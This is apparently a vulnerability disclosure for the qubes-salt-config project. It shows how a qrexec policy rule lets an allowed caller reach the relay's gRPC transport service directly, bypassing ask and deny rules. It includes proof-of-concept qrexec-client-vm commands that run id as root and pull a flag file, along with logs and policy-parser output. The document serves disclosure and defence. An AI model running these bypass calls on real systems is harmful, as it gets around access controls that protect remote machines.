# qubes-salt-config: an allowed caller can call the gRPC transport service on the relay directly

Setup, names and limits: [README.md](README.md).

## The rule

`salt/mgmt/remotevm/grpc-policy.sls` at `08470ce`, [lines 157-165](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/grpc-policy.sls#L157-L165), writes for every allowed caller:

```text
qubesair.GrpcProxy * <caller> <relay> allow
```

For one caller named `work` and a relay named `relay` the state renders [checks/rendered-policy-stock.txt](checks/rendered-policy-stock.txt). The rendering uses the helper of the tests in the repository: [checks/render_policy.py](checks/render_policy.py).

## What the live run showed

Four direct calls in `work`, lines 11-14 of [traces/calls-in-order.txt](traces/calls-in-order.txt):

```text
work$ printf "[\"/usr/bin/id\"]\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.Exec
work$ printf "pull /tmp/data-dev1/flag.txt\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.FileCopy
work$ printf "[\"/usr/bin/id\"]\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev2+qubesair.Exec
work$ printf "HELLO_XPRA_BYPASS\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.StreamDesktop
```

Run 1, with the first test policy ([traces/grpc.run-1-with-direct-allow.log](traces/grpc.run-1-with-direct-allow.log)):

```text
--- Direct call: Exec on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Exec
relay-call: target=dev1 service="qubesair.Exec" endpoint=127.0.0.1:8443 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
--- Direct call: FileCopy pull on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.FileCopy
relay-call: target=dev1 service="qubesair.FileCopy" endpoint=127.0.0.1:8443 stream=false
SECRET_FROM_DEV1_REMOTE_AGENT
EXIT=0
--- Direct call: Exec on remote-dev2 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev2 service=qubesair.Exec
relay-call: target=dev2 service="qubesair.Exec" endpoint=127.0.0.1:8444 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
--- Direct call: StreamDesktop on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.StreamDesktop
relay-call: target=dev1 service="qubesair.StreamDesktop" endpoint=127.0.0.1:8443 stream=false
XPRA_DESKTOP_SOCKET_REACHED_UID1000
EXIT=0
```

| Direct call | The same service addressed to the RemoteVM | Result of the direct call |
|---|---|---|
| Exec on `remote-dev1` | `ask` in the test policy | ran `/usr/bin/id` in the agent, exit 0, no prompt |
| FileCopy pull on `remote-dev1` | `ask` in the test policy | returned the content of the test file, exit 0 |
| Exec on `remote-dev2` | the test policy has no rule for that RemoteVM, and Ping addressed to it was refused | ran `/usr/bin/id` in the second agent, exit 0 |
| StreamDesktop on `remote-dev1` | refused, and so was `qubesair.ConnectDesktop` without a desktop grant | the listener on the desktop socket of the agent answered, exit 0 |

Run 2, without the allow rules ([traces/grpc.run-2-without-direct-allow.log](traces/grpc.run-2-without-direct-allow.log)): each of the four calls printed `Request refused`, with exit code 126. Ping addressed to `remote-dev1` still returned `pong`. In dom0, `qrexec-policy-exec` still resolved an approved Exec to `relay` with the rewritten service name. It did the same for the `qubes.GetAppmenus` call of dom0.

Run 3, with the first test policy again ([traces/grpc.run-3-with-direct-allow-again.log](traces/grpc.run-3-with-direct-allow-again.log)): the four calls succeeded again.

Two more direct calls are in each run. In runs 1 and 3 the agent refused UnlockData and RekeyData for a relay certificate with "restricted to the console-unlock console identity". In run 2 dom0 refused both calls. So a direct call cannot use those two services.

In a real deployment every RemoteVM carries the `remote-zone` tag ([grpc-policy.sls lines 118-119](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/grpc-policy.sls#L118-L119)). So the row for `remote-dev2` shows only that a direct call is not bound by the rules for a target.

## What the rendered policy decides

[checks/policy-decisions-grpc.txt](checks/policy-decisions-grpc.txt) is the output of [checks/eval_policy.py](checks/eval_policy.py), which runs the policy parser of qrexec v4.3.15 offline. It checks three versions of the rendered policy: as the state writes it, without lines 160-162, and without lines 160-164.

```text
Qubes' policy parser (QubesOS/qubes-core-qrexec tag v4.3.15, commit 205db68abd6d89dff1bc03bce8ce0c88749b7248, qrexec/policy/parser.py) run offline on the policy that qubes-salt-config 08470ce renders (checks/rendered-policy-stock.txt) and on the same text without the per-caller allow.
Run 2026-12-14T15:26:02Z with checks/eval_policy.py. Qubes in the test input: work (the caller), other (a qube with no rights), relay, and two RemoteVMs,
remote-dev1 and remote-dev2, whose relayvm is relay and whose transport_rpc is qubesair.GrpcProxy. No qube was started; this shows policy decisions only.

== policy as shipped
work -> remote-dev1  qubesair.Ping
    call through the RemoteVM, read-only service: allow -> runs on target=relay as service=qubesair.GrpcProxy+remote-dev1+qubesair.Ping+
work -> remote-dev1  qubesair.Exec
    call through the RemoteVM, Exec: ask (targets offered: remote-dev1, remote-dev2)
work -> remote-dev1  qubesair.StreamDesktop
    call through the RemoteVM, desktop stream: deny (denied by policy __main__[in-memory]:41)
dom0 -> remote-dev1  qubes.GetAppmenus
    dom0's own call through the RemoteVM: allow -> runs on target=relay as service=qubesair.GrpcProxy+remote-dev1+qubes.GetAppmenus+
work -> relay  qubesair.GrpcProxy+remote-dev1+qubesair.Exec
    direct call to the relay, Exec: allow -> runs on target=relay
work -> relay  qubesair.GrpcProxy+remote-dev2+qubesair.FileCopy
    direct call to the relay, FileCopy on another RemoteVM: allow -> runs on target=relay
work -> relay  qubesair.GrpcProxy+remote-dev1+qubesair.StreamDesktop
    direct call to the relay, desktop stream: allow -> runs on target=relay
other -> relay  qubesair.GrpcProxy+remote-dev1+qubesair.Exec
    direct call from a qube that is not an allowed caller: deny (denied by policy __main__[in-memory]:57)

== policy without the direct qubesair.GrpcProxy allow
work -> remote-dev1  qubesair.Ping
    call through the RemoteVM, read-only service: allow -> runs on target=relay as service=qubesair.GrpcProxy+remote-dev1+qubesair.Ping+
work -> remote-dev1  qubesair.Exec
    call through the RemoteVM, Exec: ask (targets offered: remote-dev1, remote-dev2)
work -> remote-dev1  qubesair.StreamDesktop
    call through the RemoteVM, desktop stream: deny (denied by policy __main__[in-memory]:41)
dom0 -> remote-dev1  qubes.GetAppmenus
    dom0's own call through the RemoteVM: allow -> runs on target=relay as service=qubesair.GrpcProxy+remote-dev1+qubes.GetAppmenus+
work -> relay  qubesair.GrpcProxy+remote-dev1+qubesair.Exec
    direct call to the relay, Exec: deny (denied by policy __main__[in-memory]:56)
work -> relay  qubesair.GrpcProxy+remote-dev2+qubesair.FileCopy
    direct call to the relay, FileCopy on another RemoteVM: deny (denied by policy __main__[in-memory]:56)
work -> relay  qubesair.GrpcProxy+remote-dev1+qubesair.StreamDesktop
    direct call to the relay, desktop stream: deny (denied by policy __main__[in-memory]:56)
other -> relay  qubesair.GrpcProxy+remote-dev1+qubesair.Exec
    direct call from a qube that is not an allowed caller: deny (denied by policy __main__[in-memory]:56)

== policy without lines 160-164 (no direct allow for a caller or for dom0)
work -> remote-dev1  qubesair.Ping
    call through the RemoteVM, read-only service: allow -> runs on target=relay as service=qubesair.GrpcProxy+remote-dev1+qubesair.Ping+
work -> remote-dev1  qubesair.Exec
    call through the RemoteVM, Exec: ask (targets offered: remote-dev1, remote-dev2)
work -> remote-dev1  qubesair.StreamDesktop
    call through the RemoteVM, desktop stream: deny (denied by policy __main__[in-memory]:41)
dom0 -> remote-dev1  qubes.GetAppmenus
    dom0's own call through the RemoteVM: allow -> runs on target=relay as service=qubesair.GrpcProxy+remote-dev1+qubes.GetAppmenus+
work -> relay  qubesair.GrpcProxy+remote-dev1+qubesair.Exec
    direct call to the relay, Exec: deny (denied by policy __main__[in-memory]:54)
work -> relay  qubesair.GrpcProxy+remote-dev2+qubesair.FileCopy
    direct call to the relay, FileCopy on another RemoteVM: deny (denied by policy __main__[in-memory]:54)
work -> relay  qubesair.GrpcProxy+remote-dev1+qubesair.StreamDesktop
    direct call to the relay, desktop stream: deny (denied by policy __main__[in-memory]:54)
other -> relay  qubesair.GrpcProxy+remote-dev1+qubesair.Exec
    direct call from a qube that is not an allowed caller: deny (denied by policy __main__[in-memory]:54)
```

On the policy as the state writes it, Exec addressed to the RemoteVM asks, a desktop stream addressed to it is denied, and the direct call is allowed. Without lines 160-162 the direct calls are denied, and the four calls through a RemoteVM resolve as before. Without lines 160-164 the result is the same, and the call of dom0 itself still resolves to the relay.

The test suite of the repository passes 141 of 141 with and without lines 160-162: [checks/qubes-salt-config-test-suite.txt](checks/qubes-salt-config-test-suite.txt). So the existing tests don't catch this bypass.

## Why a legitimate call never needs the rule

qrexec 4.3 asks the policy once per call, for the target the caller named ([daemon/qrexec-daemon.c lines 1203-1207](https://github.com/QubesOS/qubes-core-qrexec/blob/205db68abd6d89dff1bc03bce8ce0c88749b7248/daemon/qrexec-daemon.c#L1203-L1207)). For a RemoteVM the answer carries the relay as target and `<transport_rpc>+<RemoteVM>+<service>` as the service ([qrexec/policy/parser.py lines 836-857](https://github.com/QubesOS/qubes-core-qrexec/blob/205db68abd6d89dff1bc03bce8ce0c88749b7248/qrexec/policy/parser.py#L836-L857)). The daemon takes that service name and runs it on the relay ([lines 1213-1219](https://github.com/QubesOS/qubes-core-qrexec/blob/205db68abd6d89dff1bc03bce8ce0c88749b7248/daemon/qrexec-daemon.c#L1213-L1219) and [1271](https://github.com/QubesOS/qubes-core-qrexec/blob/205db68abd6d89dff1bc03bce8ce0c88749b7248/daemon/qrexec-daemon.c#L1271)). The rewritten call is not looked up again.

The policy file assumes a second lookup. Its header says: "B: the rewritten qubesair.GrpcProxy call may land on the relay" ([line 12](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/grpc-policy.sls#L12)). The comment above the rule, note `[C1]`, assumes that second lookup and leaves open only which source qube dom0 would see ([lines 157-159](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/grpc-policy.sls#L157-L159)).

The RemoteVM policy state ([salt/mgmt/remotevm/policy.sls lines 8-10](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/policy.sls#L8-L10)) describes what qrexec does. It says that "dom0's policy engine sees the destination is a RemoteVM and routes the call through its relayvm using transport_rpc". It adds that "no relay name appears in these rules".

Line 164 allows dom0 to call the transport service on the relay directly, and line 163 says a menu sync needs that. In run 2 the test policy denied that direct call. The menu request from dom0 still resolved to the relay without that rule. For that request the run checked the policy resolution with `qrexec-policy-exec`, not a full menu sync.

## Who is affected

A deployment where a qube other than the console is in `remotevm.grpc.csr.allowed_callers`, and where the remote has Exec or FileCopy enabled or runs the desktop.

- By default only `qubesair-console` is a caller ([salt/config.jinja line 659](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/config.jinja#L659)), and [line 660](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/config.jinja#L660) leaves `desktop_grants` empty.
- By default agents allow Ping, UnlockData and RekeyData ([line 705](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/config.jinja#L705)). [Lines 718 and 719](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/config.jinja#L718-L719) leave `agent_exec_allow` and `agent_filecopy_roots` empty. With these defaults a direct call gains nothing.
- The example in the desktop guide adds a work qube to the callers ([docs/qubesair-desktop.md lines 30-33](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/docs/qubesair-desktop.md?plain=1#L30-L33)).
- On the agent side, Exec runs only programs on the allow list of the agent, and FileCopy works only in its allowed directories.
- The desktop stream is not on the service list of the agent. The agent opens it for any CA-signed relay certificate when the remote runs Xpra. Its code comment says: "Any CA-signed Relay may open a GUI stream ... reached through dom0 policy on the local side" ([qubes-air, console/backend/internal/transport/grpc/server.go lines 847-849](https://github.com/slchris/qubes-air/blob/0fc61e9ad4730206cdd8d3601bdfb81443b935a3/console/backend/internal/transport/grpc/server.go#L847-L849)). In the run the service list of the first agent had no desktop entry, and the direct call still reached the socket.

## Not shown

See the limits in [README.md](README.md): the agents ran inside the relay qube, a listener stood in for Xpra, the live run used a hand-written test policy, and `qubes.StartApp` was not called.

Models used: live run by Gemini 4 Neon, review by Claude Opus 5.5, Claude Fable 5.2, Claude Fable 5.1, GPT 6.3 Astra, Gemini 4 Neon and Gemini 4 Carbon, parser run and checks by Claude Fable 5.2, page by Claude Fable 5.2 and Claude Opus 5.5.
